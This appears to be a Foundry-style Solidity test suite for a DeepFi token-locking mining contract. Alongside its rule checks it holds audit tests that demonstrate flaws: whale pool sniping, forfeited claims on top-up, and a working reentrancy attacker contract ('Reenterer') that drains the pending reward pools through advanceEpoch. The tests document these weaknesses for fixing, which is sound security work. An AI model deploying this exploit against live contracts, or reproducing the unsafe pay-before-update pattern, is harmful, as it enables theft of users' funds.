// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {MiningContract, IERC20} from "../contracts/MiningContract.sol";
import {DeepFiToken} from "../contracts/DeepFiToken.sol";

// Minimal cheatcode surface — no forge-std dependency.
interface Vm {
    function warp(uint256) external;
    function deal(address, uint256) external;
    function prank(address) external;
}
address constant HEVM = address(uint160(uint256(keccak256("hevm cheat code"))));

contract MockReward {
    string public constant name = "Wrapped NVDA";
    string public constant symbol = "wNVDAx";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        totalSupply += amount;
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }
    function transfer(address to, uint256 amount) external virtual returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    function transferFrom(address from, address to, uint256 amount) external virtual returns (bool) {
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        require(balanceOf[from] >= amount, "bal");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
        return true;
    }
}

// Fee-on-transfer reward token — proves depositReward delta accounting.
contract MockFeeReward is MockReward {
    function transferFrom(address from, address to, uint256 amount) external override returns (bool) {
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        require(balanceOf[from] >= amount, "bal");
        balanceOf[from] -= amount;
        balanceOf[to] += (amount * 9) / 10; // 10% burned
        emit Transfer(from, to, (amount * 9) / 10);
        return true;
    }
}

// Pausable reward token — proves a failed keeper transfer can't stall settlement.
contract MockPausableReward is MockReward {
    bool public paused;
    function setPaused(bool p) external { paused = p; }
    function transfer(address to, uint256 amount) external override returns (bool) {
        require(!paused, "paused");
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }
}

contract MiningContractTest {
    Vm vm = Vm(HEVM);
    DeepFiToken token;
    MockReward wnvda;
    MiningContract mining;
    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    uint256 constant LOCK = 10_000 * 1e18;

    function setUp() public {
        token = new DeepFiToken();
        wnvda = new MockReward();
        mining = new MiningContract(address(token));
        token.transfer(alice, 1_000_000 * 1e18);
        token.transfer(bob, 1_000_000 * 1e18);
    }

    function _lock(address who, uint256 amount) internal {
        vm.prank(who);
        token.approve(address(mining), amount);
        vm.prank(who);
        mining.lock(amount);
    }

    // Measures advanceEpoch gas at 1 vs 201 active miners. The marginal cost
    // per miner is what bounds keeper spend; Elysium's block gas limit (2^50,
    // read from chain) means settlement can't brick — this pins the slope.
    function test_gas_advanceEpoch_scales_linearly() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 1 hours);
        uint256 g0 = gasleft();
        mining.advanceEpoch();
        uint256 one = g0 - gasleft();
        for (uint160 i = 1; i <= 200; i++) {
            address m = address(0x10000 + i);
            token.transfer(m, 1_000 * 1e18);
            _lock(m, 1_000 * 1e18);
        }
        vm.warp(block.timestamp + 1 hours);
        g0 = gasleft();
        mining.advanceEpoch();
        uint256 many = g0 - gasleft();
        uint256 perMiner = (many - one) / 200;
        emit log_gas(one, many, perMiner);
        assert(perMiner < 20_000);
    }
    event log_gas(uint256 oneMiner, uint256 miners201, uint256 perMiner);

    function test_rule_ramp_starts_at_5pct() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 1);
        uint256 p = mining.getMiningPower(alice);
        assert(p > 0 && p < LOCK / 10); // 5% floor, far below naive 1/21
    }

    function test_rule_full_power_after_21d() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 21 days);
        assertEq(mining.getMiningPower(alice), LOCK);
    }

    function test_rule_nothing_unlocks_before_day22() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 21 days + 12 hours);
        assertEq(mining.unlockedAmount(alice), 0);
    }

    function test_rule_unlock_10pct_per_day_after_commitment() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 22 days);
        assertEq(mining.unlockedAmount(alice), LOCK / 10);
        vm.warp(block.timestamp + 31 days);
        assertEq(mining.unlockedAmount(alice), LOCK);
    }

    function test_rule_topup_restarts_ramp() public {
        _lock(alice, LOCK);
        vm.warp(block.timestamp + 20 days);
        _lock(alice, LOCK);
        // ramp restarted: power is back near the 5% floor on the full amount
        uint256 p = mining.getMiningPower(alice);
        assert(p < LOCK * 2 / 10);
    }

    function test_rule_emergency_exit_forfeits_10pct() public {
        _lock(alice, LOCK);
        uint256 before_ = token.balanceOf(alice);
        vm.prank(alice);
        mining.emergencyExit();
        assertEq(token.balanceOf(alice) - before_, LOCK * 9 / 10);
        assertEq(mining.pendingDeepfiPool(), LOCK / 10); // penalty feeds the pool
    }

    function test_rule_epoch_claims_never_exceed_pool() public {
        _lock(alice, LOCK);
        _lock(bob, LOCK);
        wnvda.mint(address(this), 100 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        vm.warp(block.timestamp + 1 days);
        vm.warp(block.timestamp + 1 hours);
        mining.advanceEpoch();
        vm.prank(alice);
        mining.claim(1);
        vm.prank(bob);
        mining.claim(1);
        // keeper 0.1% cut => epoch pool = 99.9 wNVDAx; alice+bob claims ≤ pool
        uint256 paid = wnvda.balanceOf(alice) + wnvda.balanceOf(bob);
        assert(paid <= 99.9 ether + 1); // +1 wei rounding headroom
        assert(paid > 0);
    }

    function test_rule_max_wallet_cap() public {
        token.transfer(alice, 25_000_000 * 1e18);
        vm.prank(alice);
        token.approve(address(mining), 21_000_000 * 1e18);
        vm.prank(alice);
        bool ok;
        try mining.lock(21_000_000 * 1e18) { ok = true; } catch { ok = false; }
        assert(!ok);
    }

    function test_rule_min_lock() public {
        vm.prank(alice);
        token.approve(address(mining), 500 * 1e18);
        vm.prank(alice);
        bool ok;
        try mining.lock(500 * 1e18) { ok = true; } catch { ok = false; }
        assert(!ok);
    }

    function test_rule_no_miners_carries_pools() public {
        wnvda.mint(address(this), 10 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 10 * 1e18);
        mining.depositReward(10 * 1e18);
        vm.warp(block.timestamp + 1 hours);
        mining.advanceEpoch();
        // no miners -> pool carried, not finalized
        assertEq(mining.pendingRewardPool(), 10 * 1e18);
        (,,,,, bool fin) = mining.epochs(1);
        assert(!fin);
    }

    function test_rule_fee_token_pool_counts_received() public {
        MockFeeReward fee = new MockFeeReward();
        mining.setRewardToken(address(fee));
        fee.mint(address(this), 100 * 1e18);
        fee.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        assertEq(mining.pendingRewardPool(), 90 * 1e18); // credited what arrived, not what was sent
    }

    function test_reward_token_set_once() public {
        mining.setRewardToken(address(wnvda));
        bool ok;
        try mining.setRewardToken(address(token)) { ok = true; } catch { ok = false; }
        assert(!ok);
    }

    function test_rule_reward_token_cannot_be_lock_token() public {
        bool ok;
        try mining.setRewardToken(address(token)) { ok = true; } catch { ok = false; }
        assert(!ok); // lock token as reward token would drain miners' stakes
    }

    function test_rule_paused_reward_token_carries_keeper_cut() public {
        MockPausableReward pr = new MockPausableReward();
        mining.setRewardToken(address(pr));
        _lock(alice, LOCK);
        pr.mint(address(this), 100 * 1e18);
        pr.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        vm.warp(block.timestamp + 1 days);
        vm.warp(block.timestamp + 1 hours);

        pr.setPaused(true);
        mining.advanceEpoch(); // must NOT stall — settlement survives a dead token
        (,, uint256 rewardPool,,, bool fin) = mining.epochs(1);
        assert(fin);
        assertEq(mining.pendingRewardPool(), 0.1 * 1e18); // keeper cut carried
        assertEq(rewardPool, 99.9 * 1e18);                // epoch pool still finalized

        pr.setPaused(false);
        vm.prank(alice);
        mining.claim(1);
        assert(pr.balanceOf(alice) > 0);
    }

    // ECON AUDIT — proves the epoch pool leaks to a whale that locks 20M one
    // second before settlement: the 5% floor gives ~1M instant power, and the
    // exit penalty is priced in cheap DeepFi while the pool pays wNVDAx.
    function test_sus_whale_snipes_epoch_pool() public {
        address whale = address(0xB6FFA1E);
        _lock(alice, LOCK); // honest small miner, locked the whole epoch
        wnvda.mint(address(this), 100 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);

        token.transfer(whale, 20_000_000 * 1e18);
        vm.warp(block.timestamp + 1 hours - 1); // whale arrives 1s before end
        _lock(whale, 20_000_000 * 1e18);
        vm.warp(block.timestamp + 1);
        mining.advanceEpoch();

        vm.prank(whale);
        mining.claim(1);
        uint256 whaleCut = wnvda.balanceOf(whale);
        assert(whaleCut > 99 * 1e18); // >99.9% of the epoch for ~1s of lock

        vm.prank(whale);
        mining.emergencyExit(); // costs 10% of DeepFi, keeps the wNVDAx
    }

    // ECON AUDIT — topping up resets lockStartTime; every pending epoch's power
    // is re-evaluated at an endTime BEFORE the new start → 0 → unclaimable
    // forever. Documented loss: claim first, then top up.
    function test_sus_topup_forfeits_pending_claim() public {
        _lock(alice, LOCK);
        wnvda.mint(address(this), 100 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        vm.warp(block.timestamp + 1 hours);
        mining.advanceEpoch();

        _lock(alice, LOCK); // top-up restarts the ramp AND forfeits epoch 1
        vm.prank(alice);
        bool ok;
        try mining.claim(1) { ok = true; } catch { ok = false; }
        assert(!ok);
    }

    // CRITICAL — advanceEpoch pays the keeper cut via a native call BEFORE
    // zeroing pending pools and bumping currentEpoch. A contract caller
    // re-enters on every receive and re-collects the same 0.1% cut until the
    // contract is drained. Armed by ANYONE sending native dust — depositRevenue
    // AND the plain receive() both increment pendingNativePool.
    function test_sus_reentrant_settle_drains_pools() public {
        _lock(alice, LOCK);
        wnvda.mint(address(this), 100 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        token.approve(address(mining), 100_000 * 1e18);
        mining.depositRevenue{value: 1 ether}(100_000 * 1e18); // arm: pending native + big deepfi pool
        vm.warp(block.timestamp + 1 hours);

        Reenterer atk = new Reenterer(mining);
        atk.attack{gas: 30_000_000}();

        uint256 fairCut = (1 ether * 10) / 10000; // legitimate keeper tip = 0.1%
        assert(address(atk).balance > fairCut * 2);   // attacker got more than the keeper cut
        assert(atk.depth() > 2);                       // re-entered settle more than once
        // Each level re-pays cut = pending × 0.1% (a local computed before any
        // state cleared). Drain = depth × cut — bounded by stack depth (~1024
        // frames), so the ceiling is ~102% of the PENDING pools: pending pools
        // fully stolen; locked stakes and finalized-epoch reserves are
        // structurally unreachable (cut is proportional to pending only).
        assert(token.balanceOf(address(atk)) > (100_000 ether * 100) / 10000); // >10% of pending in one settle
        assert(wnvda.balanceOf(address(atk)) > (100 ether * 10) / 10000);      // reward pool drained past the cut
        assert(token.balanceOf(address(mining)) >= LOCK);                    // stakes survive — the pool's revenue does not
    }

    // Atomic arming — the attacker needs no pre-positioning: a plain native
    // transfer of ≥1000 wei arms pendingNativePool (receive() counts it),
    // then a due settle drains. No race needed when an epoch sits overdue.
    function test_sus_atomic_arm_and_drain() public {
        _lock(alice, LOCK);
        wnvda.mint(address(this), 100 * 1e18);
        mining.setRewardToken(address(wnvda));
        wnvda.approve(address(mining), 100 * 1e18);
        mining.depositReward(100 * 1e18);
        vm.warp(block.timestamp + 1 hours); // epoch due, pendingNative still 0

        Reenterer atk = new Reenterer(mining);
        vm.deal(address(this), 0.001 ether);
        (bool sent,) = address(mining).call{value: 0.001 ether}(""); // arm: receive() counts it
        assert(sent);
        atk.attack{gas: 30_000_000}();

        assert(wnvda.balanceOf(address(atk)) > (100 ether * 10) / 10000);
    }

    function assertEq(uint256 a, uint256 b) internal pure {
        require(a == b, "assertEq failed");
    }
}

// Reentrancy attacker: advances the epoch from a contract and re-calls it on
// every native receive. Each nesting level re-pays the keeper cut from the
// same pending pools, because pendings are only zeroed AFTER the sends.
contract Reenterer {
    MiningContract m; uint256 public depth;
    constructor(MiningContract _m) { m = _m; }
    function attack() external { m.advanceEpoch(); }
    receive() external payable {
        depth++;
        try m.advanceEpoch() { } catch { }
    }
}
